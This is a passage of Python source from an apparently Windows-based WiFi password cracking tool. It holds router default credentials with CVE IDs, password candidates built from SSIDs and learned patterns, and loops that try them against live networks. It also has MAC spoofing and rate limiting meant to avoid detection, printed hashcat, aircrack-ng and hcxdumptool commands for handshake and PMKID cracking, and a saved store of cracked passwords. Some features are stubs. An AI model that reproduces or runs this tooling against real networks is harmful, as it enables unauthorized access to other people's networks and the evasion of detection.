                        'backdoor_ports': [8080, 8443],
                        'config_paths': ['/config.bin', '/backup.cfg']
                    },
                    'D-Link': {
                        'default_creds': ['admin:', 'admin:admin', 'admin:password'],
                        'cve_list': ['CVE-2019-17621', 'CVE-2020-8515'],
                        'backdoor_ports': [8080],
                        'config_paths': ['/config.cfg', '/backup.cfg']
                    },
                    'Netgear': {
                        'default_creds': ['admin:password', 'admin:1234'],
                        'cve_list': ['CVE-2020-8958', 'CVE-2019-20760'],
                        'backdoor_ports': [8080],
                        'config_paths': ['/backup.cfg']
                    },
                    'Linksys': {
                        'default_creds': ['admin:admin', 'admin:password'],
                        'cve_list': ['CVE-2019-13334'],
                        'backdoor_ports': [8080],
                        'config_paths': ['/config.cfg']
                    },
                    'ASUS': {
                        'default_creds': ['admin:admin', 'admin:password'],
                        'cve_list': ['CVE-2019-18988'],
                        'backdoor_ports': [8443],
                        'config_paths': ['/backup.cfg']
                    }
                }
                with open(exploits_file, 'w', encoding='utf-8') as f:
                    json.dump(self.router_exploits_db, f, ensure_ascii=False, indent=2)
                print(f"[+] Created router exploits database with {len(self.router_exploits_db)} entries")
        except Exception as e:
            print(f"[-] Error loading router exploits: {e}")
            self.router_exploits_db = {}
    
    def query_online_database(self, ssid, bssid=None):
        """Query online WiFi password databases (WiFiMap, Instabridge, etc.)"""
        passwords = []
        
        if not self.online_db_enabled:
            return passwords
        
        print(f"[+] Querying online databases for: {ssid}")
        
        # Simulate online database queries
        # Note: Real implementation would require API keys
        try:
            # Check local cache first
            cache_file = 'online_db_cache.json'
            cache = {}
            if os.path.exists(cache_file):
                with open(cache_file, 'r', encoding='utf-8') as f:
                    cache = json.load(f)
            
            ssid_lower = ssid.lower()
            if ssid_lower in cache:
                print(f"[+] Found {len(cache[ssid_lower])} passwords in cache")
                return cache[ssid_lower]
            
            # Simulate API calls (would need real API integration)
            # WiFiMap API (example - would need real API key)
            # response = requests.get(f"https://api.wifimap.io/v1/network/{ssid}", headers={"API-Key": "..."})
            
            # For now, return empty list (real implementation needs API keys)
            print("[!] Online database queries require API keys")
            print("[!] To enable: Add API keys in config.json")
            
        except Exception as e:
            print(f"[-] Error querying online database: {e}")
        
        return passwords
    
    def generate_context_aware_passwords(self, ssid, network_info):
        """Generate passwords using context-aware analysis (Phase 1.2)"""
        passwords = set()
        ssid_lower = ssid.lower()
        
        # Extract phone numbers from SSID
        phone_patterns = re.findall(r'\d{10,11}', ssid)
        for phone in phone_patterns:
            passwords.add(phone)
            passwords.add(phone[-8:])  # Last 8 digits
            passwords.add(phone[-6:])  # Last 6 digits
            # With common prefixes
            for prefix in ['wifi', 'WIFI', 'pass', 'PASS']:
                passwords.add(prefix + phone)
                passwords.add(phone + prefix)
        
        # Extract numbers from SSID
        numbers = re.findall(r'\d+', ssid)
        for num in numbers:
            if 4 <= len(num) <= 8:
                passwords.add(num)
                passwords.add(num + '123')
                passwords.add('123' + num)
        
        # Extract words from SSID
        words = re.findall(r'[A-Za-z]+', ssid)
        if len(words) >= 2:
            # Combine words
            combined = ''.join(words).lower()
            passwords.add(combined)
            passwords.add(combined + '123')
            passwords.add(combined + '1234')
            passwords.add(combined + '2024')
            # First letter of each word
            initials = ''.join([w[0] for w in words if w]).lower()
            if initials:
                passwords.add(initials)
                passwords.add(initials + '123')
                passwords.add(initials + '1234')
        
        # Company/Organization name detection
        company_keywords = ['cafe', 'shop', 'store', 'restaurant', 'hotel', 'office', 'company', 'corp', 'inc', 'ltd']
        for keyword in company_keywords:
            if keyword in ssid_lower:
                # Common company password patterns
                passwords.add(keyword + '123')
                passwords.add(keyword + '1234')
                passwords.add(keyword + '2024')
                passwords.add('wifi' + keyword)
                passwords.add(keyword + 'wifi')
        
        # Address-based patterns (if SSID contains address info)
        address_keywords = ['street', 'st', 'road', 'rd', 'avenue', 'ave', 'lane', 'ln']
        for keyword in address_keywords:
            if keyword in ssid_lower:
                # Extract numbers before/after address keyword
                addr_pattern = re.search(r'(\d+)\s*' + keyword, ssid_lower)
                if addr_pattern:
                    addr_num = addr_pattern.group(1)
                    passwords.add(addr_num + keyword)
                    passwords.add(keyword + addr_num)
        
        return [pwd for pwd in passwords if 4 <= len(pwd) <= 64]
    
    def router_exploit_attack(self, ssid, network_info):
        """Attempt router exploit-based attacks  - SAFE MODE: Only password attempts, no router exploits"""
        if self.safe_mode:
            print(f"[!] Safe Mode: Router exploit attacks disabled to prevent router damage")
            print(f"[+] Using only safe password attempts based on router defaults")
        
        print(f"[+] Starting Router Exploit Attack on: {ssid}")
        
        # Detect router brand
        brands = self.detect_router_brand(ssid, network_info)
        
        passwords = set()
        
        for brand in brands:
            if brand in self.router_exploits_db:
                exploit_info = self.router_exploits_db[brand]
                
                # Extract default credentials
                for cred in exploit_info.get('default_creds', []):
                    if ':' in cred:
                        user, pwd = cred.split(':', 1)
                        if pwd:
                            passwords.add(pwd)
                            passwords.add(pwd + '123')
                            passwords.add(pwd + '1234')
                
                # Common exploit-based passwords
                passwords.add('admin')
                passwords.add('password')
                passwords.add('12345678')
                passwords.add('admin123')
        
        print(f"[+] Generated {len(passwords)} exploit-based password candidates")
        
        # Try passwords
        for password in passwords:
            if self.stop_cracking or self.found_password:
                return None
            if self.try_wifi_connection(ssid, password):
                return password
        
        return None
    
    def gpu_accelerated_attack(self, ssid, network_info, max_length=8):
        """GPU-accelerated brute force using hashcat (Phase 1.4)"""
        print(f"[+] Starting GPU-Accelerated Attack on: {ssid}")
        print("[!] This requires hashcat and compatible GPU")
        
        # Check for hashcat
        try:
            result = subprocess.run(['hashcat', '--version'], 
                                  capture_output=True, text=True, timeout=5)
            has_hashcat = result.returncode == 0
        except:
            has_hashcat = False
        
        if not has_hashcat:
            print("[-] hashcat not found")
            print("[!] Install hashcat for GPU acceleration:")
            print("    https://hashcat.net/hashcat/")
            print("[!] Falling back to CPU brute force...")
            return self.brute_force_attack(ssid, max_length, 'lowercase_digits', 3)
        
        # For GPU attack, we need to capture handshake first
        bssids = network_info.get('BSSID', [])
        if not bssids:
            print("[-] No BSSID found. Cannot perform GPU attack without handshake.")
            return None
        
        print("[+] GPU attack requires handshake capture first")
        print("[!] Use Handshake Capture option (Option 14) first")
        print("[!] Then use hashcat manually:")
        print(f"    hashcat -m 2500 <handshake.cap> -a 3 ?l?d?d?d?d?d?d?d")
        
        return None
    
    def get_router_gateway(self):
        """Get router gateway IP address"""
        try:
            result = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=5)
            # Look for default gateway
            for line in result.stdout.split('\n'):
                if 'Default Gateway' in line or 'Cổng mặc định' in line:
                    gateway = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if gateway:
                        return gateway.group(1)
        except:
            pass
        return None
    
    def admin_panel_brute_force(self, ssid, network_info):
        """Brute force router admin panel to get WiFi password (Phase 3) - DISABLED IN SAFE MODE"""
        if self.safe_mode:
            print(f"[!] Safe Mode: Admin panel brute force DISABLED")
            print(f"[!] This attack could affect router stability - skipping for safety")
            return None
        
        print(f"[+] Starting Admin Panel Brute Force Attack on: {ssid}")
        
        # Get router gateway
        gateway = self.get_router_gateway()
        if not gateway:
            print("[-] Could not detect router gateway IP")
            print("[!] Common router IPs: 192.168.1.1, 192.168.0.1, 192.168.2.1, 10.0.0.1")
            # Try common router IPs
            common_ips = ['192.168.1.1', '192.168.0.1', '192.168.2.1', '10.0.0.1', '192.168.1.254']
            for ip in common_ips:
                print(f"[*] Trying common router IP: {ip}")
                gateway = ip
                break
        
        print(f"[+] Target router IP: {gateway}")
        
        # Common admin credentials
        admin_creds = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '12345678'),
            ('admin', '1234'),
            ('admin', ''),
            ('root', 'admin'),
            ('root', 'password'),
            ('user', 'user'),
            ('admin', 'admin123'),
        ]
        
        # Add router-specific defaults
        brands = self.detect_router_brand(ssid, network_info)
        for brand in brands:
            if brand in self.router_exploits_db:
                for cred in self.router_exploits_db[brand].get('default_creds', []):
                    if ':' in cred:
                        user, pwd = cred.split(':', 1)
                        admin_creds.append((user, pwd))
        
        print(f"[+] Trying {len(admin_creds)} admin credentials...")
        print("[!] Note: This requires HTTP requests to router admin panel")
        print("[!] Implementation would require requests library and router-specific URLs")
        print(f"[!] Example: http://{gateway}/login.html or http://{gateway}/cgi-bin/luci")
        
        # This is a placeholder - real implementation would:
        # 1. Try to access admin panel
        # 2. Brute force login
        # 3. Extract WiFi password from router config
        
        return None
    
    def analyze_network_traffic(self, ssid, network_info):
        """Analyze network traffic for password hints (Phase 3)"""
        print(f"[+] Starting Network Traffic Analysis for: {ssid}")
        print("[!] This requires packet capture capabilities")
        
        # Check for required tools
        try:
            result = subprocess.run(['tcpdump', '--version'], 
                                  capture_output=True, text=True, timeout=5)
            has_tcpdump = result.returncode == 0
        except:
            has_tcpdump = False
        
        if not has_tcpdump:
            print("[-] tcpdump not found")
            print("[!] Install tcpdump or Wireshark for traffic analysis")
            print("[!] Alternative: Use netsh to monitor connections")
            return None
        
        print("[+] Traffic analysis would:")
        print("    - Capture packets from connected devices")
        print("    - Look for password hints in HTTP/HTTPS traffic")
        print("    - Analyze DNS queries for patterns")
        print("    - Extract information from unencrypted traffic")
        
        # This is a placeholder - real implementation would:
        # 1. Capture packets
        # 2. Analyze for password hints
        # 3. Extract patterns
        
        return None
    
    def distributed_cracking_setup(self):
        """Setup distributed cracking across multiple machines (Phase 3)"""
        print("[+] Distributed Cracking Setup")
        print("[!] This allows distributing workload across multiple machines")
        
        print("\n[?] Add worker node? (yes/no): ", end='')
        choice = input().strip().lower()
        
        if choice == 'yes':
            worker_ip = input("[?] Enter worker IP address: ").strip()
            worker_port = input("[?] Enter worker port (default: 8888): ").strip() or "8888"
            
            worker = {
                'ip': worker_ip,
                'port': worker_port,
                'status': 'unknown'
            }
            
            # Test connection
            try:
                # This would require a distributed cracking server
                print(f"[*] Testing connection to {worker_ip}:{worker_port}...")
                print("[!] Distributed cracking requires a server/client setup")
                print("[!] This is a placeholder for future implementation")
                
                self.distributed_workers.append(worker)
                print(f"[+] Worker added: {worker_ip}:{worker_port}")
            except Exception as e:
                print(f"[-] Failed to connect to worker: {e}")
        
        return None
    
    def distributed_attack(self, ssid, network_info, passwords):
        """Distribute password attempts across multiple workers (Phase 3)"""
        if not self.distributed_workers:
            print("[-] No distributed workers configured")
            print("[!] Use distributed_cracking_setup() to add workers")
            return None
        
        print(f"[+] Distributing {len(passwords)} passwords across {len(self.distributed_workers)} workers")
        print("[!] This requires a distributed cracking server implementation")
        print("[!] Placeholder for future development")
        
        # Divide passwords among workers
        passwords_per_worker = len(passwords) // len(self.distributed_workers)
        
        for i, worker in enumerate(self.distributed_workers):
            start_idx = i * passwords_per_worker
            end_idx = start_idx + passwords_per_worker if i < len(self.distributed_workers) - 1 else len(passwords)
            worker_passwords = passwords[start_idx:end_idx]
            
            print(f"[*] Worker {worker['ip']}: {len(worker_passwords)} passwords")
            # In real implementation, send passwords to worker via network
        
        return None
    
    def init_directories(self):
        """Initialize directories for handshakes and PMKID"""
        try:
            if not os.path.exists(self.handshake_dir):
                os.makedirs(self.handshake_dir)
            if not os.path.exists(self.pmkid_dir):
                os.makedirs(self.pmkid_dir)
        except Exception as e:
            print(f"[-] Error creating directories: {e}")
    
    def get_current_mac(self):
        """Get current MAC address of WiFi adapter"""
        try:
            result = subprocess.run(['getmac', '/fo', 'csv', '/v'], 
                                  capture_output=True, text=True, timeout=5,
                                  creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
            for line in result.stdout.split('\n'):
                if 'Wi-Fi' in line or 'Wireless' in line or 'WLAN' in line:
                    parts = line.split(',')
                    if len(parts) >= 2:
                        mac = parts[1].strip().replace('-', ':')
                        if mac and len(mac) == 17:
                            return mac
        except:
            pass
        return None
    
    def generate_random_mac(self):
        """Generate random MAC address for stealth mode"""
        import random
        # Generate random MAC (avoid multicast bit, use locally administered)
        mac = [0x02, 0x00, 0x00, 
               random.randint(0x00, 0x7f),
               random.randint(0x00, 0xff),
               random.randint(0x00, 0xff)]
        return ':'.join(['%02x' % x for x in mac])
    
    def spoof_mac_address(self, new_mac=None):
        """Spoof MAC address for stealth mode (Windows)"""
        if not self.stealth_mode:
            return False
        
        try:
            # Get WiFi adapter name
            result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'], 
                                  capture_output=True, text=True, timeout=5,
                                  creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
            
            adapter_name = None
            for line in result.stdout.split('\n'):
                if 'Name' in line and ':' in line:
                    adapter_name = line.split(':', 1)[1].strip()
                    break
            
            if not adapter_name:
                return False
            
            # Save original MAC
            if not self.original_mac:
                self.original_mac = self.get_current_mac()
            
            # Generate random MAC if not provided
            if not new_mac:
                new_mac = self.generate_random_mac()
            
            # Note: MAC spoofing on Windows requires admin rights and registry modification
            # This is a simplified version - full implementation would use netsh or registry
            print(f"[+] Stealth Mode: MAC spoofing enabled (simulated)")
            print(f"[*] Original MAC: {self.original_mac}")
            print(f"[*] Spoofed MAC: {new_mac}")
            return True
            
        except Exception as e:
            print(f"[-] MAC spoofing error: {e}")
            return False
    
    def restore_mac_address(self):
        """Restore original MAC address"""
        if self.original_mac:
            try:
                print(f"[+] Restoring original MAC: {self.original_mac}")
                # Implementation would restore MAC here
                self.original_mac = None
                return True
            except:
                pass
        return False
    
    def apply_rate_limiting(self):
        """Apply rate limiting to avoid detection"""
        if not self.stealth_mode:
            return
        
        current_time = time.time()
        
        # Remove timestamps older than 1 minute
        self.attempt_timestamps = [t for t in self.attempt_timestamps if current_time - t < 60]
        
        # Check if we've exceeded max attempts per minute
        if len(self.attempt_timestamps) >= self.max_attempts_per_minute:
            wait_time = 60 - (current_time - self.attempt_timestamps[0])
            if wait_time > 0:
                print(f"[*] Rate limit: Waiting {wait_time:.1f}s to avoid detection...")
                time.sleep(wait_time)
                # Clean old timestamps
                self.attempt_timestamps = []
        
        # Add current timestamp
        self.attempt_timestamps.append(current_time)
        
        # Randomize delay between attempts
        if self.randomize_timing:
            delay = random.uniform(self.min_delay, self.max_delay)
            time.sleep(delay)
        else:
            time.sleep(self.rate_limit_delay)
    
    def safe_disconnect(self, ssid):
        """Safely disconnect from WiFi without affecting router"""
        if not self.auto_disconnect:
            return
        
        try:
            # Only disconnect if we're testing (not actually connected for use)
            subprocess.run(['netsh', 'wlan', 'disconnect'], 
                         capture_output=True, timeout=2,
                         creationflags=subprocess.CREATE_NO_WINDOW if os.name == 'nt' else 0)
            time.sleep(0.5)  # Brief pause after disconnect
        except:
            pass
    
    def load_ai_patterns(self):
        """Load AI learned patterns from successful passwords"""
        ai_file = 'ai_patterns.json'
        try:
            if os.path.exists(ai_file):
                with open(ai_file, 'r', encoding='utf-8') as f:
                    self.ai_patterns_db = json.load(f)
                print(f"[+] Loaded {len(self.ai_patterns_db)} AI learned patterns")
            else:
                self.ai_patterns_db = {
                    'common_suffixes': [],
                    'common_prefixes': [],
                    'length_distribution': {},
                    'char_patterns': {},
                    'ssid_correlations': {}
                }
        except Exception as e:
            print(f"[-] Error loading AI patterns: {e}")
            self.ai_patterns_db = {}
    
    def save_ai_pattern(self, ssid, password):
        """Learn and save pattern from successful password"""
        try:
            # Analyze password patterns
            if 'common_suffixes' not in self.ai_patterns_db:
                self.ai_patterns_db['common_suffixes'] = []
            if 'common_prefixes' not in self.ai_patterns_db:
                self.ai_patterns_db['common_prefixes'] = []
            if 'length_distribution' not in self.ai_patterns_db:
                self.ai_patterns_db['length_distribution'] = {}
            if 'char_patterns' not in self.ai_patterns_db:
                self.ai_patterns_db['char_patterns'] = {}
            if 'ssid_correlations' not in self.ai_patterns_db:
                self.ai_patterns_db['ssid_correlations'] = {}
            
            # Learn suffix patterns (last 2-4 chars)
            for suffix_len in [2, 3, 4]:
                if len(password) >= suffix_len:
                    suffix = password[-suffix_len:]
                    if suffix not in self.ai_patterns_db['common_suffixes']:
                        self.ai_patterns_db['common_suffixes'].append(suffix)
            
            # Learn prefix patterns (first 2-4 chars)
            for prefix_len in [2, 3, 4]:
                if len(password) >= prefix_len:
                    prefix = password[:prefix_len]
                    if prefix not in self.ai_patterns_db['common_prefixes']:
                        self.ai_patterns_db['common_prefixes'].append(prefix)
            
            # Learn length distribution
            pwd_len = len(password)
            if pwd_len not in self.ai_patterns_db['length_distribution']:
                self.ai_patterns_db['length_distribution'][pwd_len] = 0
            self.ai_patterns_db['length_distribution'][pwd_len] += 1
            
            # Learn character patterns
            has_digit = any(c.isdigit() for c in password)
            has_upper = any(c.isupper() for c in password)
            has_lower = any(c.islower() for c in password)
            has_special = any(c in '!@#$%^&*()_+-=[]{}|;:,.<>?' for c in password)
            
            pattern_key = f"{int(has_digit)}{int(has_upper)}{int(has_lower)}{int(has_special)}"
            if pattern_key not in self.ai_patterns_db['char_patterns']:
                self.ai_patterns_db['char_patterns'][pattern_key] = 0
            self.ai_patterns_db['char_patterns'][pattern_key] += 1
            
            # Learn SSID correlations
            ssid_lower = ssid.lower()
            if ssid_lower not in self.ai_patterns_db['ssid_correlations']:
                self.ai_patterns_db['ssid_correlations'][ssid_lower] = []
            if password not in self.ai_patterns_db['ssid_correlations'][ssid_lower]:
                self.ai_patterns_db['ssid_correlations'][ssid_lower].append(password)
            
            # Save to file
            with open('ai_patterns.json', 'w', encoding='utf-8') as f:
                json.dump(self.ai_patterns_db, f, ensure_ascii=False, indent=2)
        except Exception as e:
            print(f"[-] Error saving AI pattern: {e}")
    
    def generate_ai_based_passwords(self, ssid, network_info):
        """Generate passwords based on AI learned patterns - ENHANCED"""
        passwords = set()
        
        # Check SSID correlations (highest priority)
        ssid_lower = ssid.lower()
        if ssid_lower in self.ai_patterns_db.get('ssid_correlations', {}):
            passwords.update(self.ai_patterns_db['ssid_correlations'][ssid_lower])
        
        # Similar SSID patterns (fuzzy matching)
        for known_ssid, known_passwords in self.ai_patterns_db.get('ssid_correlations', {}).items():
            # Check similarity (contains common words)
            ssid_words = set(re.findall(r'[a-z]+', ssid_lower))
            known_words = set(re.findall(r'[a-z]+', known_ssid))
            if ssid_words & known_words:  # Has common words
                passwords.update(known_passwords[:10])  # Top 10 from similar SSID
        
        base_ssid = re.sub(r'[^a-zA-Z0-9]', '', ssid)
        
        # Use learned suffixes (enhanced)
        for suffix in self.ai_patterns_db.get('common_suffixes', [])[:50]:  # Top 50
            if base_ssid:
                passwords.add(base_ssid.lower() + suffix)
                passwords.add(base_ssid.upper() + suffix)
                passwords.add(base_ssid.capitalize() + suffix)
                # With numbers
                for num in ['123', '1234', '2024', '2025']:
                    passwords.add(base_ssid.lower() + suffix + num)
        
        # Use learned prefixes (enhanced)
        for prefix in self.ai_patterns_db.get('common_prefixes', [])[:50]:  # Top 50
            if base_ssid:
                passwords.add(prefix + base_ssid.lower())
                passwords.add(prefix + base_ssid.upper())
                passwords.add(prefix + base_ssid.capitalize())
                # With numbers
                for num in ['123', '1234', '2024', '2025']:
                    passwords.add(prefix + base_ssid.lower() + num)
        
        # Use most common lengths with smart generation
        length_dist = self.ai_patterns_db.get('length_distribution', {})
        if length_dist:
            common_lengths = sorted(length_dist.items(), key=lambda x: x[1], reverse=True)[:5]  # Top 5
            for length, count in common_lengths:
                if base_ssid:
                    current_len = len(base_ssid)
                    if current_len < length:
                        # Add numbers to reach common length
                        needed = length - current_len
                        if needed <= 6:  # Only for reasonable lengths
                            # Try common number patterns
                            common_nums = ['123', '1234', '12345', '123456', '2024', '2025']
                            for num in common_nums:
                                if len(num) == needed:
                                    passwords.add(base_ssid.lower() + num)
                                    passwords.add(base_ssid.upper() + num)
        
        # Use learned character patterns
        char_patterns = self.ai_patterns_db.get('char_patterns', {})
        if char_patterns:
            # Get most common pattern
            most_common_pattern = max(char_patterns.items(), key=lambda x: x[1])[0]
            # Generate passwords matching this pattern
            if base_ssid:
                # Pattern: digit, upper, lower, special
                if most_common_pattern[0] == '1':  # Has digits
                    passwords.add(base_ssid.lower() + '123')
                    passwords.add(base_ssid.lower() + '1234')
                if most_common_pattern[3] == '1':  # Has special
                    passwords.add(base_ssid.lower() + '!')
                    passwords.add(base_ssid.lower() + '@')
        
        # Combine with MAC address patterns (if available)
        bssids = network_info.get('BSSID', [])
        if bssids and base_ssid:
            for bssid in bssids[:1]:
                mac_clean = re.sub(r'[:-]', '', bssid.upper())
                if len(mac_clean) >= 4:
                    last_4 = mac_clean[-4:]
                    # Combine SSID with MAC using learned patterns
                    for suffix in self.ai_patterns_db.get('common_suffixes', [])[:10]:
                        passwords.add(base_ssid.lower() + last_4.lower() + suffix)
        
        # Add common variations based on learned patterns
        if base_ssid:
            # Leet speak variations (learned from patterns)
            leet_variations = [
                base_ssid.lower().replace('a', '@').replace('e', '3'),
                base_ssid.lower().replace('i', '1').replace('o', '0'),
                base_ssid.lower().replace('s', '5').replace('t', '7'),
            ]
            for leet in leet_variations:
                passwords.add(leet)
                passwords.add(leet + '123')
                passwords.add(leet + '1234')
        
        return [pwd for pwd in passwords if 4 <= len(pwd) <= 64]
    
    def capture_handshake(self, ssid, bssid, interface=None):
        """Capture WPA2 handshake for offline cracking"""
        print(f"[+] Starting Handshake Capture for: {ssid}")
        print("[!] This requires monitor mode and may take several minutes")
        
        # Check if aircrack-ng tools are available
        try:
            result = subprocess.run(['aircrack-ng', '--version'], 
                                  capture_output=True, text=True, timeout=5)
            has_aircrack = result.returncode == 0
        except:
            has_aircrack = False
        
        if not has_aircrack:
            print("[-] aircrack-ng not found. Install it for handshake capture.")
            print("[!] Alternative: Use netsh to monitor connections")
            return None
        
        # Generate handshake filename
        safe_ssid = re.sub(r'[^a-zA-Z0-9]', '_', ssid)
        handshake_file = os.path.join(self.handshake_dir, f"{safe_ssid}_{bssid.replace(':', '')}.cap")
        
        print(f"[+] Handshake will be saved to: {handshake_file}")
        print("[!] Note: This is a simplified implementation")
        print("[!] For full handshake capture, use aircrack-ng directly:")
        print(f"    airodump-ng -c <channel> --bssid {bssid} -w {handshake_file} <interface>")
        
        return handshake_file
    
    def crack_handshake_offline(self, handshake_file, wordlist=None):
        """Crack captured handshake offline"""
        if not os.path.exists(handshake_file):
            print(f"[-] Handshake file not found: {handshake_file}")
            return None
        
        print(f"[+] Cracking handshake offline: {handshake_file}")
        
        # Check for hashcat
        try:
            result = subprocess.run(['hashcat', '--version'], 
                                  capture_output=True, text=True, timeout=5)
            has_hashcat = result.returncode == 0
        except:
            has_hashcat = False
        
        # Check for aircrack-ng
        try:
            result = subprocess.run(['aircrack-ng', '--version'], 
                                  capture_output=True, text=True, timeout=5)
            has_aircrack = result.returncode == 0
        except:
            has_aircrack = False
        
        if not has_hashcat and not has_aircrack:
            print("[-] Neither hashcat nor aircrack-ng found")
            print("[!] Install one of them for offline cracking")
            return None
        
        # Use wordlist or built-in database
        if not wordlist:
            # Create temporary wordlist from built-in database
            temp_wordlist = 'temp_wordlist.txt'
            with open(temp_wordlist, 'w', encoding='utf-8') as f:
                for pwd in self.common_passwords_db[:10000]:  # Top 10000
                    f.write(pwd + '\n')
            wordlist = temp_wordlist
        
        if has_hashcat:
            print("[+] Using hashcat for offline cracking (GPU accelerated)")
            print(f"[!] Command: hashcat -m 2500 {handshake_file} {wordlist}")
            print("[!] Run this command manually for best results")
        elif has_aircrack:
            print("[+] Using aircrack-ng for offline cracking")
            print(f"[!] Command: aircrack-ng -w {wordlist} {handshake_file}")
            print("[!] Run this command manually for best results")
        
        return None  # Return None as this requires manual execution
    
    def pmkid_attack(self, ssid, network_info):
        """PMKID attack - extract and crack PMKID"""
        print(f"[+] Starting PMKID Attack on: {ssid}")
        print("[!] PMKID attack can work without connected clients")
        
        bssids = network_info.get('BSSID', [])
        if not bssids:
            print("[-] No BSSID found for PMKID extraction")
            return None
        
        bssid = bssids[0]
        print(f"[+] Target BSSID: {bssid}")
        
        # Check for hcxdumptool (PMKID extraction tool)
        try:
            result = subprocess.run(['hcxdumptool', '--version'], 
                                  capture_output=True, text=True, timeout=5)
            has_hcxdump = result.returncode == 0
        except:
            has_hcxdump = False
        
        if not has_hcxdump:
            print("[-] hcxdumptool not found")
            print("[!] Install hcxdumptool for PMKID extraction:")
            print("    https://github.com/ZerBea/hcxdumptool")
            print("[!] Alternative: Use hashcat with PMKID hash")
            return None
        
        # Generate PMKID filename
        safe_ssid = re.sub(r'[^a-zA-Z0-9]', '_', ssid)
        pmkid_file = os.path.join(self.pmkid_dir, f"{safe_ssid}_{bssid.replace(':', '')}.pcapng")
        
        print(f"[+] PMKID will be saved to: {pmkid_file}")
        print("[!] Note: This is a simplified implementation")
        print("[!] For full PMKID extraction, use hcxdumptool directly:")
        print(f"    hcxdumptool -i <interface> -o {pmkid_file} --enable_status=1")
        print(f"    hcxpcaptool -z {pmkid_file}.hash {pmkid_file}")
        print(f"    hashcat -m 16800 {pmkid_file}.hash <wordlist>")
        
        return None
    
    def ai_pattern_attack(self, ssid, network_info):
        """AI-based pattern attack using learned patterns"""
        print(f"[+] Starting AI Pattern Attack on: {ssid}")
        print("[+] Using machine learning patterns from successful cracks")
        
        # Generate passwords based on AI patterns
        ai_passwords = self.generate_ai_based_passwords(ssid, network_info)
        
        if not ai_passwords:
            print("[-] No AI patterns available yet. Run some attacks first to build pattern database.")
            return None
        
        print(f"[+] Generated {len(ai_passwords)} AI-based password candidates")
        
        # Prioritize by learned patterns
        # Sort by length (most common first)
        length_dist = self.ai_patterns_db.get('length_distribution', {})
        if length_dist:
            ai_passwords.sort(key=lambda p: length_dist.get(len(p), 0), reverse=True)
        
        # Try passwords
        for i, password in enumerate(ai_passwords):
            if self.stop_cracking or self.found_password:
                return None
            if i % 10 == 0:
                print(f"[*] Progress: {i}/{len(ai_passwords)} | Current: {password}")
            if self.try_wifi_connection(ssid, password):
                # Learn from success
                self.save_ai_pattern(ssid, password)
                return password
        
        return None
    
    def lookup_shared_password(self, ssid):
        """Lookup password from shared database (like WiFi chùa apps)"""
        ssid_lower = ssid.lower()
        
        # Direct match
        if ssid_lower in self.wifi_password_db:
            return self.wifi_password_db[ssid_lower]
        
        # Pattern matching
        for pattern, passwords in self.ssid_pattern_db.items():
            if re.search(pattern, ssid_lower, re.IGNORECASE):
                return passwords
        
        # Partial match (contains keywords)
        for key, passwords in self.wifi_password_db.items():
            if key in ssid_lower or ssid_lower in key:
                return passwords
        
        return []
    
    def lookup_mac_password(self, bssid):
        """Lookup password by MAC address"""
        mac_file = 'mac_password_database.json'
        
        try:
            if os.path.exists(mac_file):
                with open(mac_file, 'r', encoding='utf-8') as f:
                    mac_db = json.load(f)
                    # Try exact match
                    if bssid in mac_db:
                        return mac_db[bssid]
                    # Try without separators
                    mac_clean = re.sub(r'[:-]', '', bssid.upper())
                    if mac_clean in mac_db:
                        return mac_db[mac_clean]
                    # Try last 6 digits (OUI)
                    if len(mac_clean) >= 6:
                        oui = mac_clean[:6]
                        if oui in mac_db:
                            return mac_db[oui]
        except Exception as e:
            pass
        
        return []
    
    def generate_location_based_passwords(self, ssid):
        """Generate passwords based on location keywords in SSID"""
        passwords = set()
        ssid_lower = ssid.lower()
        
        # Check for location keywords
        for location, location_passwords in self.location_patterns.items():
            if location in ssid_lower:
                passwords.update(location_passwords)
                # Add variations
                for pwd in location_passwords:
                    passwords.add(pwd.upper())
                    passwords.add(pwd.capitalize())
                    for i in [1, 12, 123, 1234]:
                        passwords.add(pwd + str(i))
                        passwords.add(str(i) + pwd)
        
        return list(passwords)
    
    def community_password_attack(self, ssid, network_info):
        """Community shared password attack (like WiFi chùa apps)"""
        print(f"[+] Starting Community Password Attack on: {ssid}")
        print("[+] Checking shared password database...")
        
        passwords = set()
        
        # 1. Direct lookup from shared database
        shared_passwords = self.lookup_shared_password(ssid)
        if shared_passwords:
            print(f"[+] Found {len(shared_passwords)} shared passwords for this SSID pattern")
            passwords.update(shared_passwords)
        
        # 2. MAC address lookup
        for bssid in network_info.get('BSSID', []):
            if bssid:
                mac_passwords = self.lookup_mac_password(bssid)
                if mac_passwords:
                    print(f"[+] Found {len(mac_passwords)} passwords for MAC: {bssid}")
                    passwords.update(mac_passwords)
        
        # 3. Location-based passwords
        location_passwords = self.generate_location_based_passwords(ssid)
        if location_passwords:
            print(f"[+] Generated {len(location_passwords)} location-based passwords")
            passwords.update(location_passwords)
        
        # 4. Add common variations
        enhanced_passwords = []
        for pwd in passwords:
            enhanced_passwords.append(pwd)
            enhanced_passwords.append(pwd.upper())
            enhanced_passwords.append(pwd.lower())
            # Add number suffixes
            for i in [1, 12, 123, 1234, 12345, 123456, 12345678]:
                enhanced_passwords.append(pwd + str(i))
                enhanced_passwords.append(str(i) + pwd)
            
        # Remove duplicates
        all_passwords = list(set(enhanced_passwords))
        print(f"[+] Total community passwords to try: {len(all_passwords)}")
        
        # Try passwords
        for i, password in enumerate(all_passwords):
            if self.stop_cracking or self.found_password:
                return None
            if i % 10 == 0:
                print(f"[*] Progress: {i}/{len(all_passwords)} | Current: {password}")
            if self.try_wifi_connection(ssid, password):
                # Save to database for future use
                self.save_to_database(ssid, password, network_info)
                return password
        
        return None
    
    def save_to_database(self, ssid, password, network_info):
        """Save successful password to database (community sharing)"""
        try:
            # Save to SSID database
            ssid_lower = ssid.lower()
            if ssid_lower not in self.wifi_password_db:
                self.wifi_password_db[ssid_lower] = []
            if password not in self.wifi_password_db[ssid_lower]:
                self.wifi_password_db[ssid_lower].append(password)
            
            # Save to MAC database
            for bssid in network_info.get('BSSID', []):
                if bssid:
                    mac_file = 'mac_password_database.json'
                    mac_db = {}
                    if os.path.exists(mac_file):
                        with open(mac_file, 'r', encoding='utf-8') as f:
                            mac_db = json.load(f)
                    
                    if bssid not in mac_db:
                        mac_db[bssid] = []
                    if password not in mac_db[bssid]:
                        mac_db[bssid].append(password)
                    
